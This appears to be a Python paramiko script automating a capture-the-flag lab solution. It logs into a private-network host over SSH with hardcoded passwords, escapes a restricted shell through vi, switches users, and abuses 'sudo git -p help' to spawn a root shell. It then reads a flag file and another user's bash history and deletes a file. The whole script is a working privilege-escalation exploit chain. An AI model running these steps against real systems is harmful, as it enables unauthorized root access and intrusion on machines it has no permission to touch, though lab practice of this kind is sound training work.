#!/usr/bin/env python3
import time, select, paramiko

def drain(chan, wait=1.0):
    end = time.time() + wait; buf=b""
    while time.time() < end:
        r,_,_ = select.select([chan],[],[],0.2)
        if r:
            try: d=chan.recv(65535)
            except Exception: break
            if not d: break
            buf+=d; end=time.time()+0.4
    print(buf.decode(errors="replace"), end="")

c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect("10.0.2.8", port=7744, username="tom", password="parturient",
          timeout=15, allow_agent=False, look_for_keys=False)
chan = c.invoke_shell(width=200, height=50); drain(chan,1.2)
chan.send("vi\n"); time.sleep(1.2); drain(chan,0.6)
chan.send(":set shell=/bin/bash\n"); time.sleep(0.3)
chan.send(":shell\n"); time.sleep(1.0); drain(chan,0.6)
chan.send("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"); time.sleep(0.4)
chan.send("su jerry\n"); time.sleep(1.0); drain(chan,0.6)
chan.send("adipiscing\n"); time.sleep(1.2); drain(chan,0.8)
chan.send("sudo /usr/bin/git -p help config\n"); time.sleep(2.5); drain(chan,1.5)
chan.send("!/bin/sh\n"); time.sleep(1.5); drain(chan,1.0)

for cmd in [
    "cat /home/jerry/flag4.txt",
    "cat /home/jerry/.bash_history",
    "rm -f /home/tom/.swp; ls -la /home/tom",
]:
    chan.send(cmd+"\n"); time.sleep(1.8); drain(chan,1.8)
c.close()
